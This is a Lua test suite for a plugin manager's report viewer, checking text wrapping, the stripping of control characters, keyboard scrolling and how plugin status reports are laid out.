-- The report viewer (`clutch.report`, `cmd=report`), the screen it shares with the run viewer
-- (`clutch.pane`), and the floating pane the Plugins actions open reports in.
--
--   tests/run.sh rex tests/report_spec.lua
--   luajit tests/report_spec.lua

local script_path = debug.getinfo(1, "S").source:gsub("^@", "")
local root_dir = script_path:match("^(.*)/tests/[^/]+$") or "."
package.path = root_dir .. "/lua/?.lua;" .. root_dir .. "/lua/?/init.lua;" .. package.path
package.path = root_dir .. "/tests/?.lua;" .. package.path

local Actions = require("clutch.actions")
local Fs = require("clutch.core.fs")
local Config = require("clutch.core.config")
local Git = require("clutch.manage.git")
local Job = require("clutch.manage.job")
local Manage = require("clutch.manage")
local Pane = require("clutch.pane")
local Platform = require("clutch.core.platform")
local Process = require("clutch.core.process")
local Report = require("clutch.report")
local Script = require("clutch.script")
local UI = require("clutch.ui")
local Util = require("clutch.core.util")
local clutch = require("clutch")
local T = require("helpers.build").new("report")

io.stderr:write("Running clutch.rex report viewer tests in " .. _VERSION .. "...\n")

local assert_eq, assert_true = T.assert_eq, T.assert_true

--- setup() with every path under a directory of its own; returns the options.
local function setup(name, extra)
  local opts = T.options(Util.join(T.tmp, name), extra)
  clutch.setup({}, opts)
  return opts
end

--- A viewer environment that records what is written and never really waits. `on_sleep(n, e)`
--- runs at the nth sleep; each sleep takes `tick` seconds of the fake clock (default 0). Keys
--- put in `typed` are read one at a time. The pane is `e.columns` by `e.rows`.
--- For line input, `on_wait(n, e)` supplies the nth line.
local function env(on_sleep, tick, on_wait)
  local e = { out = {}, sleeps = 0, waits = 0, time = 1000, typed = {}, columns = 40, rows = 12, focused = 0 }
  e.key = function()
    return table.remove(e.typed, 1)
  end
  e.focus = function()
    e.focused = e.focused + 1
  end
  e.write = function(s)
    e.out[#e.out + 1] = s
  end
  e.sleep = function()
    e.sleeps = e.sleeps + 1
    e.time = e.time + (tick or 0)
    if e.sleeps > 200 then
      error("the viewer never ended", 0)
    end
    if on_sleep then
      on_sleep(e.sleeps, e)
    end
  end
  e.wait = function()
    e.waits = e.waits + 1
    if on_wait then
      return on_wait(e.waits, e)
    end
    return nil
  end
  e.now = function()
    return e.time
  end
  e.size = function()
    return e.columns, e.rows
  end
  e.text = function()
    return table.concat(e.out)
  end
  return e
end

--- `text` without escape sequences.
local function plain(text)
  text = text:gsub("\27%][^\27]*\27\\", "")
  text = text:gsub("\27%[[%d;?]*[A-Za-z]", "")
  return text
end

--- What the screen shows after the last time the view drew it: the text from the last move of
--- the cursor to the top on.
local function screen(e)
  local text = e.text()
  local at
  local from = 1
  while true do
    local i = text:find("\27[H", from, true)
    if not i then
      break
    end
    at, from = i, i + 1
  end
  return plain(text:sub(at or 1))
end

local function has(text, needle, msg)
  assert_true(text:find(needle, 1, true), (msg or "expected") .. " `" .. needle .. "` in:\n" .. text)
end

local function lacks(text, needle, msg)
  assert_true(not text:find(needle, 1, true), (msg or "unexpected") .. " `" .. needle .. "` in:\n" .. text)
end

--- Type `keys` at sleep `n`.
local function typing(at)
  return function(n, e)
    if at[n] then
      e.typed = at[n]
    end
  end
end

T.test("pane: width counts columns, and wrap breaks at spaces under the line's own text", function()
  assert_eq(Pane.width("abc"), 3)
  assert_eq(Pane.width("é⠋✓"), 3, "one column each")
  assert_eq(Pane.width("日本"), 4, "East Asian wide characters take two")
  assert_eq(Pane.width("a😀"), 3, "and so does everything past the Basic Multilingual Plane")

  assert_eq(Pane.indent_of("  WARN       text"), 13, "a summary line wraps under its text")
  assert_eq(Pane.indent_of("    text"), 4)
  assert_eq(Pane.indent_of("text"), 0)

  assert_eq(table.concat(Pane.wrap("short", 20, 4), "|"), "short")
  assert_eq(table.concat(Pane.wrap("", 20, 4), "|"), "")
  local pieces = Pane.wrap("  WARN       one two three four five six seven", 30, 13)
  assert_eq(table.concat(pieces, "|"), "  WARN       one two three|             four five six|             seven")
  for _, piece in ipairs(pieces) do
    assert_true(Pane.width(piece) <= 30)
  end
  -- A word longer than a line is cut; a break never lands inside the label.
  assert_eq(
    table.concat(Pane.wrap("  ISSUE      /a/very/long/path/with/no/spaces/at/all", 30, 13), "|"),
    "  ISSUE      /a/very/long/path|             /with/no/spaces/a|             t/all"
  )
  assert_eq(table.concat(Pane.wrap("ab cdefghijkl", 8, 0), "|"), "ab|cdefghij|kl")
  -- Wide characters are never split, and count double.
  assert_eq(table.concat(Pane.wrap("日本語のテキスト", 8, 0), "|"), "日本語の|テキスト")
  -- An exact fit isn't wrapped.
  assert_eq(#Pane.wrap(("x"):rep(30), 30, 0), 1)
end)

T.test("pane: clean leaves only printable text", function()
  assert_eq(Pane.clean("plain text, ~!@"), "plain text, ~!@")
  assert_eq(Pane.clean("a\27[2Jb\tc\0d\r\n\127e"), "a[2Jb\tcde", "C0 controls and DEL go; a tab stays")
  assert_eq(Pane.clean("é ⠋ 日本 😀 ✓"), "é ⠋ 日本 😀 ✓", "well-formed characters stay")
  -- C1 controls: U+009B is CSI and U+009D is OSC to a terminal that takes them.
  assert_eq(Pane.clean("a\194\155[2Jb"), "a[2Jb", "U+009B")
  assert_eq(Pane.clean("a\194\157" .. "0;title\194\156b"), "a0;titleb", "U+009D and U+009C")
  assert_eq(Pane.clean("\194\128x\194\159"), "x", "the first and the last of them")
  assert_eq(Pane.clean("\194\160x"), "\194\160x", "U+00A0, the first character after them, stays")
  -- The same controls as bare bytes, and every other byte that isn't part of a character.
  assert_eq(Pane.clean("a\155[2Jb"), "a[2Jb", "a bare 0x9B")
  assert_eq(Pane.clean("a\128\191\255b"), "ab", "stray continuation bytes and 0xFF")
  assert_eq(Pane.clean("a\226\130"), "a", "a character cut short")
  assert_eq(Pane.clean("a\226\130b"), "ab")
  assert_eq(Pane.clean("a\192\155b"), "ab", "an overlong form of a control")
  assert_eq(Pane.clean("a\224\130\155b"), "ab", "a longer overlong form")
  assert_eq(Pane.clean("a\237\160\128b"), "ab", "a surrogate")
  assert_eq(Pane.clean("a\244\144\128\128b"), "ab", "past U+10FFFF")
  assert_eq(Pane.clean("a\194\194\155b"), "ab", "a lead byte, then a C1 control")
  assert_eq(Pane.clean(""), "")
  -- Whatever comes in, no byte below 0x20 but a tab comes out, and no C1 control.
  local bytes = {}
  for b = 0, 255 do
    bytes[#bytes + 1] = string.char(b)
  end
  local all = table.concat(bytes)
  for _, text in ipairs({ all, all:reverse(), all .. all:reverse() }) do
    local cleaned = Pane.clean(text)
    assert_true(not cleaned:find("[%z\1-\8\10-\31\127]"), "a control character survived")
    assert_true(not cleaned:find("\194[\128-\159]"), "a C1 control survived")
    assert_eq(Pane.clean(cleaned), cleaned, "cleaning again changes nothing")
  end
end)

T.test("pane: layout cleans, wraps, and colors each line", function()
  local rows = Pane.layout({
    "  ok         fine",
    "  WARN       a\27[2Jb one two three four five",
    { text = "heading", style = "bold" },
    { text = "  abc1234    subject", label = "yellow" },
    "",
    { text = "", style = "dim" },
  }, 30)
  assert_eq(rows[1], "  \27[32mok        \27[0m fine")
  assert_eq(rows[2], "  \27[33mWARN      \27[0m a[2Jb one two", "no control character survives")
  assert_eq(rows[3], "             three four five", "a wrapped line continues under the text")
  assert_eq(rows[4], "\27[1mheading\27[0m")
  assert_eq(rows[5], "  \27[33mabc1234   \27[0m subject", "a label can be given a color")
  assert_eq(rows[6], "")
  assert_eq(rows[7], "", "an empty line carries no escapes")
  assert_eq(#rows, 7)
end)

T.test("pane: read_key names the keys that send escape sequences", function()
  local function read(...)
    local typed = { ... }
    local sleeps = 0
    local k = Pane.read_key(function()
      return table.remove(typed, 1)
    end, function()
      sleeps = sleeps + 1
    end)
    return k, #typed, sleeps
  end
  assert_eq(read(), nil)
  assert_eq(read("x"), "x")
  assert_eq(read("\27", "[", "A"), "up")
  assert_eq(read("\27", "[", "B"), "down")
  assert_eq(read("\27", "O", "B"), "down", "application cursor keys")
  assert_eq(read("\27", "[", "5", "~"), "pgup")
  assert_eq(read("\27", "[", "6", "~"), "pgdn")
  assert_eq(read("\27", "[", "H"), "home")
  assert_eq(read("\27", "[", "F"), "end")
  assert_eq(read("\27", "[", "1", ";", "5", "C"), "other", "an unknown sequence is read to its end")
  local k, left = read("\27", "[", "A", "q")
  assert_eq(k, "up")
  assert_eq(left, 1, "and nothing after it")
  -- Escape itself: nothing follows, even a moment later.
  local esc, _, sleeps = read("\27")
  assert_eq(esc, "esc")
  assert_eq(sleeps, 1, "it waits once for the rest of a sequence")
end)

local VIEW = {
  title = "Plugins: Demo",
  items = { "  ok         alpha", "  ISSUE      beta: broken", { text = "  a note", style = "dim" } },
  mark = "fail",
  headline = "1 plugin has issues",
}

T.test("pane: a view that fits shows everything, and any key but an arrow closes it", function()
  local e = env(typing({ [2] = { "\27", "[", "B" }, [3] = { "\27", "[", "5", "~" }, [5] = { "x" } }))
  Pane.view(VIEW, { pane = true, keys = true }, e)
  assert_eq(e.sleeps, 5, "arrows and the wheel don't close it")
  assert_eq(
    screen(e),
    "Plugins: Demo\n\n  ok         alpha\n  ISSUE      beta: broken\n  a note\n\n✗ 1 plugin has issues\nPress any key to close"
  )
  local text = e.text()
  has(text, "\27[1mPlugins: Demo\27[0m")
  has(text, "\27[31m✗ 1 plugin has issues\27[0m")
  has(text, "  \27[31mISSUE     \27[0m beta: broken")
  lacks(text, "\27[?1049h", "it stays on the main screen")
  assert_eq(text:sub(-6), "\27[?25h", "the cursor is back at the end")
  assert_eq(e.focused, 1, "it asks for focus (the second ask comes later)")
  assert_eq(e.waits, 0)

  -- Escape and q close it too. The marks: ok, warn, none.
  for _, k in ipairs({ { "\27" }, { "q" }, { "\n" } }) do
    e = env(typing({ [1] = k }))
    Pane.view({ title = "T", items = { "one" }, mark = "ok", headline = "Fine" }, { pane = true, keys = true }, e)
    has(e.text(), "\27[32m✓ Fine\27[0m")
  end
  e = env(typing({ [1] = { "x" } }))
  Pane.view({ title = "T", items = { "one" }, mark = "warn", headline = "Hm" }, { pane = true, keys = true }, e)
  has(e.text(), "\27[33m! Hm\27[0m")
  e = env(typing({ [1] = { "x" } }))
  Pane.view({ title = "T", items = { "one" } }, { pane = true, keys = true }, e)
  assert_eq(screen(e), "T\n\none\n\nPress any key to close")

  -- It asks for focus again half a second in.
  e = env(typing({ [Pane.REFOCUS_LOOK + 2] = { "x" } }))
  Pane.view(VIEW, { pane = true, keys = true }, e)
  assert_eq(e.focused, 2)
end)

T.test("pane: a view taller than the pane scrolls", function()
  local items = {}
  for i = 1, 12 do
    items[i] = "line " .. i
  end
  local view = { title = "Plugins: Long", items = items, mark = "ok", headline = "Twelve lines" }
  -- 10 rows: the title and a blank row, five lines, a blank row, the headline, and the prompt.
  local seen = {}
  local e
  e = env(function(n)
    seen[n] = screen(e)
    local keys = {
      [1] = { "x" }, -- not a key that scrolls: nothing happens
      [2] = { "j" },
      [3] = { "\27", "[", "B" },
      [4] = { " " },
      [5] = { "G" },
      [6] = { "\27", "[", "6", "~" }, -- already at the end
      [7] = { "k" },
      [8] = { "b" },
      [9] = { "g" },
      [10] = { "\27", "[", "A" }, -- already at the top
      [11] = { "\27", "[", "F" },
      [12] = { "q" },
    }
    e.typed = keys[n] or {}
  end)
  e.rows = 10
  Pane.view(view, { pane = true, keys = true }, e)
  assert_eq(e.sleeps, 12)

  local function shows(n, first, last)
    local want = { "Plugins: Long", "" }
    for i = first, last do
      want[#want + 1] = "line " .. i
    end
    want[#want + 1] = ""
    want[#want + 1] = "✓ Twelve lines"
    want[#want + 1] = ("↑↓/Space scroll · q close   %d–%d of 12"):format(first, last)
    assert_eq(seen[n], table.concat(want, "\n"), "at sleep " .. n)
  end
  shows(1, 1, 5)
  shows(2, 1, 5)
  shows(3, 2, 6)
  shows(4, 3, 7)
  shows(5, 7, 11) -- a page is four lines, so one stays in sight
  shows(6, 8, 12)
  shows(7, 8, 12)
  shows(8, 7, 11)
  shows(9, 3, 7)
  shows(10, 1, 5)
  shows(11, 1, 5)
  shows(12, 8, 12)

  local text = e.text()
  has(text, "\27[?1049h\27[?1007h\27[?7l", "the alternate screen, where the wheel scrolls, and no wrapping")

  -- The prompt says as much as the pane has room for.
  for columns, want in pairs({
    [60] = "↑↓ scroll · Space page · q close   1–5 of 12",
    [45] = "↑↓ scroll · Space page · q close   1–5 of 12",
    [44] = "↑↓/Space scroll · q close   1–5 of 12",
    [20] = "q close   1–5 of 12",
    -- Too narrow for the headline on one row: it takes two, and the lines one fewer.
    [12] = "1–4 of 12",
    [8] = "1–4 of ",
  }) do
    local narrow = env(typing({ [1] = { "q" } }))
    narrow.columns, narrow.rows = columns, 10
    Pane.view(view, { pane = true, keys = true }, narrow)
    assert_eq(screen(narrow):match("[^\n]*$"), want, columns .. " columns")
  end
  local restore = "\27[?7h\27[?1007l\27[?1049l\27[?25h"
  assert_eq(text:sub(-#restore), restore, "all put back at the end")
  -- Only a move redraws.
  local _, draws = text:gsub("\27%[H", "")
  assert_eq(draws, 9)

  -- A headline longer than the pane is wide goes on under its own text, in its color, and the
  -- lines get the rows that are left. It never takes more than three rows.
  view.headline = "Twelve lines, and a good deal more to say about every one of them"
  view.mark = "fail"
  local narrow = env(typing({ [1] = { "q" } }))
  narrow.columns, narrow.rows = 30, 10
  Pane.view(view, { pane = true, keys = true }, narrow)
  assert_eq(
    screen(narrow),
    table.concat({
      "Plugins: Long",
      "",
      "line 1",
      "line 2",
      "line 3",
      "",
      "✗ Twelve lines, and a good",
      "  deal more to say about",
      "  every one of them",
      "q close   1–3 of 12",
    }, "\n")
  )
  has(narrow.text(), "\27[31m✗ Twelve lines, and a good\27[0m")
  has(narrow.text(), "\27[31m  deal more to say about\27[0m")
  narrow = env(typing({ [1] = { "q" } }))
  narrow.columns, narrow.rows = 16, 10
  Pane.view(view, { pane = true, keys = true }, narrow)
  has(screen(narrow), "\n\n✗ Twelve lines,\n  and a good\n  deal more to\n1–3 of 12")
  -- The same headline fits in line mode.
  narrow = env()
  narrow.columns, narrow.rows = 30, 30
  Pane.view(view, { pane = true }, narrow)
  has(plain(narrow.text()), "\n\n✗ Twelve lines, and a good\n  deal more to say about\n  every one of them\n")
end)

T.test("pane: the view follows the pane's size", function()
  local items = {}
  for i = 1, 6 do
    items[i] = "word" .. i .. " and some more text here"
  end
  local seen = {}
  local e
  e = env(function(n)
    seen[n] = screen(e)
    if n == 1 then
      e.typed = { "G" }
    elseif n == 2 then
      -- Narrower and shorter: lines wrap, and fewer fit.
      e.columns, e.rows = 16, 8
    elseif n == 4 then
      e.columns, e.rows = 40, 20
    elseif n == 6 then
      e.typed = { "x" }
    end
  end, Pane.SIZE_SECONDS)
  e.rows = 9
  Pane.view({ title = "T", items = items }, { pane = true, keys = true }, e)
  -- 9 rows: five lines at a time (no headline: one row fewer below).
  has(seen[1], "word1 and some more text here\n")
  has(seen[1], "1–5 of 6")
  has(seen[2], "2–6 of 6")
  -- 8 rows of 16 columns: four rows at a time, of lines wrapped to 15 columns.
  has(seen[3], "word2 and some\nmore text here\n")
  has(seen[3], "of 12")
  lacks(seen[3], "word1")
  -- 20 rows: everything fits again, so any key closes, on the main screen.
  has(seen[5], "word1 and some more text here\n")
  has(seen[5], "Press any key to close")
  assert_eq(e.sleeps, 6)
  assert_eq(e.text():sub(-6), "\27[?25h")
  local _, on = e.text():gsub("\27%[%?1049h", "")
  local _, off = e.text():gsub("\27%[%?1049l", "")
  assert_eq(on, 1)
  assert_eq(off, 1, "left the alternate screen when the view stopped scrolling")
end)

T.test("pane: without keys reports start at the top and page by line input; run by hand nothing is drawn", function()
  local items = {}
  for i = 1, 30 do
    items[i] = "  ok         line " .. i
  end
  local view = { title = "Plugins: Long", items = items, mark = "ok", headline = "Thirty\27[2J lines" }
  local commands = { "", "b", "G", "g", "j\r", "k", "q" }
  local pages = {}
  local e = env(nil, nil, function(n, pane)
    pages[n] = screen(pane)
    return commands[n]
  end)
  Pane.view(view, { pane = true }, e)
  has(pages[1], "Plugins: Long")
  has(pages[1], "1–7 of 30")
  lacks(pages[1], "line 30")
  has(pages[2], "7–13 of 30")
  has(pages[3], "1–7 of 30")
  has(pages[4], "line 30")
  has(pages[4], "Enter close")
  has(pages[5], "1–7 of 30")
  has(pages[6], "2–8 of 30")
  has(pages[7], "1–7 of 30")
  assert_eq(#pages, 7)
  has(e.text(), "\27[?1049l")
  lacks(e.text(), "\27[?1007h", "wheel events must not enter the command line")

  e = env(nil, nil, function(n)
    if n <= 5 then
      return ""
    end
    return nil
  end)
  Pane.view(view, { pane = true }, e)
  assert_eq(e.waits, 5, "Enter closes at the end")

  e = env(nil, nil, function(n, pane)
    if n == 1 then
      pane.rows = 40
      return "G"
    end
    return nil
  end)
  Pane.view(view, { pane = true }, e)
  has(screen(e), "Press Enter to close")
  assert_eq(e.waits, 2, "EOF closes the resized view")

  for _, wait in ipairs({
    function()
      return nil
    end,
    function()
      error("closed stdin")
    end,
  }) do
    e = env(nil, nil, wait)
    Pane.view(view, { pane = true }, e)
    has(screen(e), "line 1\n")
    has(screen(e), "line 30\n\n✓ Thirty[2J lines")
    has(e.text(), "\27[?1049l\27[2J", "return to the normal screen before printing the report")
  end

  e = env()
  Pane.view(view, {}, e)
  local want = {}
  for i = 1, 30 do
    want[i] = items[i]
  end
  want[#want + 1] = "Thirty[2J lines"
  assert_eq(e.text(), table.concat(want, "\n") .. "\n", "no escapes, no title, no wrapping, no wait")
  assert_eq(e.waits + e.sleeps + e.focused, 0)
end)

T.test("pane: line commands use the resized page before deciding to close", function()
  local view = { title = "Resize", items = {} }
  for i = 1, 20 do
    view.items[i] = tostring(i)
  end
  local pages = {}
  local e = env(nil, nil, function(n, pane)
    pages[n] = screen(pane)
    if n == 1 then
      pane.rows = 12
      return "j"
    elseif n == 2 then
      return "G"
    elseif n == 3 then
      pane.rows = 9
      return ""
    end
    return "q"
  end)
  e.rows = 30
  Pane.view(view, { pane = true }, e)
  has(pages[1], "Press Enter to close")
  has(pages[2], "2–9 of 20")
  has(pages[3], "13–20 of 20")
  has(pages[4], "16–20 of 20")
end)

--- The view of report `name` for `res`.
local function view_of(name, res, args)
  return Report.view(name, res, args)
end

--- The lines of report `name` for `res`, as text.
local function lines(name, res, args)
  local view = Report.view(name, res, args)
  local out = {}
  for _, item in ipairs(view.items) do
    out[#out + 1] = type(item) == "table" and item.text or item
  end
  return table.concat(out, "\n"), view
end

--- A plugin as `Manage.status()` lists it: installed from a URL, not loaded, with `fields` on top.
local function plugin(name, fields)
  local p = {
    name = name,
    dir = "/p/" .. name,
    url = "https://example.test/" .. name,
    installed = true,
    loaded = false,
    lazy = false,
    local_plugin = false,
    dev = false,
    virtual = false,
    pin = false,
    cond = true,
    dirty = false,
    held_back = false,
    dependencies = {},
  }
  for k, v in pairs(fields or {}) do
    p[k] = v
  end
  return p
end

--- What `Manage.status()` answers for a config with every kind of plugin.
local function status_of_everything()
  return {
    root = "/p",
    lockfile = "/c/clutch-lock.json",
    plugins = {
      plugin("alpha", {
        loaded = true,
        load_time_ms = 1.234,
        load_reason = { start = true },
        branch = "main",
        commit = "abc1234",
      }),
      plugin("beta-long-name", {
        lazy = true,
        tag = "v1.2.0",
        branch = "main",
        commit = "bcd2345",
        full_commit = "bcd2345aaaa",
        locked_commit = "bcd2345",
        pin = true,
        dirty = true,
        dependencies = { "alpha", "gone" },
      }),
      plugin("broke", { error = "init failed:\n  boom", loaded = true, branch = "main", commit = "cde3456" }),
      plugin("gone", { installed = false, branch = "dev" }),
      plugin("native", {
        needs_build = "never built",
        held_back = true,
        commit = "def4567",
        full_commit = "def4567aaaa",
        locked_commit = "0000000",
        build = { ok = false, error = "make: no rule" },
      }),
      plugin("off", { cond = false, lazy = true, commit = "ef05678" }),
      plugin("virt", { virtual = true, local_plugin = true, loaded = true, dir = false, url = false }),
      plugin("waiting", { commit = "f016789", build = { ok = true, commit = "f016789", adopted = true } }),
      plugin("clutch.rex", {
        me = true,
        managed = false,
        skip_reason = "it has local changes",
        loaded = true,
        branch = "main",
        commit = "4490e05",
      }),
    },
    disabled = { "old" },
    to_clean = { { name = "stray", dir = "/p/stray" } },
  }
end

T.test("report: status is one table of every plugin, problems first", function()
  local function line(label, name, notes)
    return (("  %-10s %-14s  %s"):format(label, name, notes or ""):gsub(" +$", ""))
  end
  local text, view = lines("status", status_of_everything())
  assert_eq(
    text,
    table.concat({
      line("ERROR", "broke", "main@cde3456"),
      "             init failed: boom",
      line("missing", "gone"),
      line("held back", "native", "def4567"),
      "             not loaded: needs build: never built (make: no rule)",
      line("loaded", "alpha", "main@abc1234 · 1.23ms"),
      line("loaded", "virt", "virtual"),
      line("loaded", "clutch.rex", "main@4490e05 · does not update itself"),
      line("lazy", "beta-long-name", "v1.2.0 · pinned · dirty"),
      line("installed", "waiting", "f016789"),
      line("cond=false", "off", "ef05678"),
      "",
      "  disabled   old",
      line("unused", "stray", "/p/stray"),
      "",
      "  plugins in /p · lockfile /c/clutch-lock.json",
    }, "\n")
  )
  assert_eq(view.title, "Plugins: Status")
  assert_eq(view.mark, "fail")
  assert_eq(
    view.headline,
    "9 plugins: 1 error, 1 missing, 1 held back, 3 loaded, 1 lazy, 1 installed, 1 cond=false · 1 disabled · 1 unused"
  )

  -- Each state has its color; `installed` here isn't the green of a run's summary.
  local colors = {}
  for _, item in ipairs(view.items) do
    if type(item) == "table" and item.label then
      colors[#colors + 1] = item.label
    end
  end
  assert_eq(table.concat(colors, " "), "red yellow yellow green green green plain plain dim dim dim")
  local shown = Pane.layout(view.items, 100)
  assert_eq(shown[1], "  \27[31mERROR     \27[0m broke           main@cde3456")
  assert_eq(shown[6], "  \27[32mloaded    \27[0m alpha           main@abc1234 · 1.23ms")
  assert_eq(shown[10], line("installed", "waiting", "f016789"), "no color")
  -- A row too long for the pane goes on under the column after the name; what is wrong with a
  -- plugin, under the names.
  shown = Pane.layout(view.items, 40)
  has(
    plain(table.concat(shown, "\n")),
    "\n             not loaded: needs build:\n             never built (make: no rule)\n"
  )
  shown = Pane.layout(view.items, 60)
  has(
    plain(table.concat(shown, "\n")),
    line("loaded", "clutch.rex", "main@4490e05 · does not update") .. "\n" .. string.rep(" ", 29) .. "itself\n"
  )

  -- A load error comes with Lua's traceback: the table says what went wrong, and no more.
  local traced = status_of_everything()
  traced.plugins[3].error =
    "Failed to setup plugin `broke`\n/p/broke/init.lua:1: boom\nstack traceback:\n\t[G]: in function 'error'\n\t/p/broke/init.lua:1: in function 'setup'"
  text = lines("status", traced)
  has(text, "             Failed to setup plugin `broke` /p/broke/init.lua:1: boom\n  missing    gone")

  -- What is worst decides the mark: a missing or held-back plugin is a warning.
  local res = status_of_everything()
  table.remove(res.plugins, 3)
  local _, warned = lines("status", res)
  assert_eq(warned.mark, "warn")
  res = { plugins = { plugin("alpha", { loaded = true }), plugin("z", { lazy = true }) }, disabled = {}, to_clean = {} }
  text, view = lines("status", res)
  assert_eq(text, "  loaded     alpha\n  lazy       z")
  -- A block without its approval says so, whatever state its plugin is in.
  local waiting = { plugins = {
    plugin("alpha", { loaded = true, block_approval = "Block approval required" }),
  } }
  local block_text, block_view = lines("status", waiting)
  assert_eq(block_text, "  loaded     alpha\n             Block approval required")
  assert_eq(block_view.mark, "warn")
  waiting.plugins[1].needs_build = "never built"
  block_text = lines("status", waiting)
  has(block_text, "needs build: never built\n             Block approval required")
  assert_eq(view.mark, "ok")
  assert_eq(view.headline, "2 plugins: 1 loaded, 1 lazy")
  -- An incomplete checkout says what finishes it in git's own words: an update and a restore
  -- alike, and when a retry takes force=true. A build that is owed but didn't hold the plugin
  -- back is `unbuilt`.
  res.plugins = {
    plugin("a", { incomplete = Git.SUBMODULES_INCOMPLETE, submodules_incomplete = true, held_back = true }),
    plugin("b", { incomplete = Git.CHECKOUT_INCOMPLETE, checkout_incomplete = true }),
    plugin("c", { incomplete = Git.DISCARD_INCOMPLETE, discard_incomplete = true }),
    plugin("d", { incomplete = Git.GIT_UNREADABLE }),
    plugin("e", { needs_build = "the build changed", loaded = true }),
    plugin("f", { broken = "a link to nowhere", installed = false }),
  }
  text, view = lines("status", res)
  assert_eq(
    text,
    table.concat({
      "  broken     f",
      "             a link to nowhere",
      "  held back  a",
      "             not loaded: its submodules are not set up for the checked-out commit (run Plugins: Update or Plugins: Restore)",
      "  incomplete b",
      "             an update or restore stopped partway through its checkout, so its files may be half changed (run it again; if its files no longer match the target, with force=true)",
      "  incomplete c",
      "             a forced update or restore didn't finish, so its files may be half changed (run it again with force=true)",
      "  incomplete d",
      "             its git metadata can't be read, so whether an update left it half changed is unknown",
      "  unbuilt    e",
      "             needs build: the build changed",
    }, "\n")
  )
  assert_eq(view.mark, "fail")
  assert_eq(view.headline, "6 plugins: 1 broken, 1 held back, 3 incomplete, 1 unbuilt")

  -- Held back is what the running config did, and it lasts until the config loads again:
  -- after the build ran or the checkout was finished, the plugin is still not loaded, and
  -- isn't listed as healthy.
  res.plugins = {
    plugin("z", { lazy = true, held_back = true, held_back_reason = "the build has not run yet" }),
    plugin("y", { held_back = true }),
  }
  text, view = lines("status", res)
  assert_eq(
    text,
    table.concat({
      "  held back  z",
      "             not loaded: what held it back is gone (the build has not run yet): run Plugins: Reload Rex Config",
      "  held back  y",
      "             not loaded: what held it back is gone: run Plugins: Reload Rex Config",
    }, "\n")
  )
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "2 plugins: 2 held back")
  -- A plugin held back after it loaded isn't "not loaded": it reads no more of its modules.
  res.plugins = {
    plugin("w", { loaded = true, held_back = true, incomplete = Git.CHECKOUT_INCOMPLETE, checkout_incomplete = true }),
    plugin("v", { loaded = true, held_back = true, needs_build = "the build step changed since the last build" }),
    plugin("u", { loaded = true, held_back = true, held_back_reason = Git.SUBMODULES_INCOMPLETE }),
  }
  text, view = lines("status", res)
  assert_eq(
    text,
    table.concat({
      "  held back  w",
      "             loaded, but reads no more of its modules: " .. Git.CHECKOUT_INCOMPLETE,
      "  held back  v",
      "             loaded, but reads no more of its modules: needs build: the build step changed since the last build",
      "  held back  u",
      "             loaded, but reads no more of its modules: what held it back is gone (its submodules are not set up for the checked-out commit): run Plugins: Reload Rex Config",
    }, "\n")
  )
  assert_eq(view.mark, "warn")

  -- A long name doesn't push every row's columns out, and nothing at all is said plainly.
  res.plugins =
    { plugin(string.rep("n", 40), { loaded = true, commit = "abc1234" }), plugin("b", { lazy = true, tag = "v1" }) }
  text = lines("status", res)
  assert_eq(
    text,
    "  loaded     " .. string.rep("n", 40) .. "  abc1234\n  lazy       b" .. string.rep(" ", 23) .. "  v1"
  )
  text, view = lines("status", { plugins = {}, root = "/p" })
  assert_eq(text, "  No plugins in the config\n\n  plugins in /p")
  assert_eq(view.headline, nil)
end)

T.test("status warns when a running config verified a different commit than the checkout", function()
  local p = plugin("sample", { loaded = true, full_commit = ("a"):rep(40), runtime_commit = ("b"):rep(40) })
  local response = { plugins = { p } }
  local text, view = lines("status", response)
  has(text, "check reload")
  assert_eq(view.mark, "warn")
  text, view = lines("status", response, { plugin = p.name })
  has(text, p.runtime_commit)
  assert_eq(view.mark, "warn")
  p.held_back = true
  text, view = lines("status", response)
  has(text, "held back")
  has(text, "loaded, but reads no more of its modules")
  has(text, "verified a different commit")
  assert_eq(view.mark, "warn")
  p.held_back = false
  p.runtime_commit = p.full_commit
  text, view = lines("status", response, { plugin = p.name })
  assert_eq(text:find("different from the checkout", 1, true), nil)
  assert_eq(view.mark, nil)
end)

T.test("report: status of one plugin says everything known about it", function()
  local res = status_of_everything()
  local text, view = lines("status", res, { plugin = "alpha" })
  assert_eq(view.title, "Plugins: Status · alpha")
  assert_eq(
    text,
    table.concat({
      "  state      loaded in 1.23ms (at startup)",
      "  commit     abc1234 on main",
      "  source     https://example.test/alpha",
      "  directory  /p/alpha",
    }, "\n")
  )
  assert_eq(view.mark, nil)
  assert_eq(view.headline, nil)
  assert_eq(view.items[1].label, "green")
  assert_eq(view.items[2].label, "dim", "a fact's label is quiet, whatever it says")

  text, view = lines("status", res, { plugin = "beta-long-name" })
  assert_eq(
    text,
    table.concat({
      "  state      lazy: not loaded yet",
      "  commit     bcd2345 on main, tag v1.2.0, with uncommitted changes",
      "  locked     bcd2345",
      "  pinned     Update leaves it where it is",
      "  source     https://example.test/beta-long-name",
      "  directory  /p/beta-long-name",
      "  requires   alpha, gone",
    }, "\n")
  )
  assert_eq(view.mark, nil)

  text, view = lines("status", res, { plugin = "broke" })
  has(text, "  state      loaded\n  ERROR      init failed: boom\n  commit     cde3456 on main\n")
  assert_eq(view.mark, "fail")
  assert_eq(view.headline, "Failed to load")
  assert_eq(view.items[2].label, "red")
  -- Lua's traceback follows what went wrong, a frame to a line, quietly.
  res.plugins[3].error =
    "Failed to setup plugin `broke`\n/p/broke/init.lua:1: boom\nstack traceback:\n\t[G]: in function 'error'\n\t/p/broke/init.lua:1: in function 'setup'"
  text, view = lines("status", res, { plugin = "broke" })
  has(
    text,
    table.concat({
      "  ERROR      Failed to setup plugin `broke` /p/broke/init.lua:1: boom",
      "             [G]: in function 'error'",
      "             /p/broke/init.lua:1: in function 'setup'",
      "  commit     cde3456 on main",
    }, "\n")
  )
  assert_eq(view.items[3].style, "dim")
  assert_eq(view.items[4].style, "dim")

  text, view = lines("status", res, { plugin = "gone" })
  has(text, "  state      not installed\n  branch     dev\n  source     https://example.test/gone\n")
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "Not installed")

  text, view = lines("status", res, { plugin = "native" })
  assert_eq(
    text,
    table.concat({
      "  state      not loaded: held back",
      "  build      needs to run: never built",
      "  build      last run failed: make: no rule",
      "  commit     def4567",
      "  locked     0000000 (the checkout is at another commit)",
      "  source     https://example.test/native",
      "  directory  /p/native",
    }, "\n")
  )
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "Not loaded: needs a build")

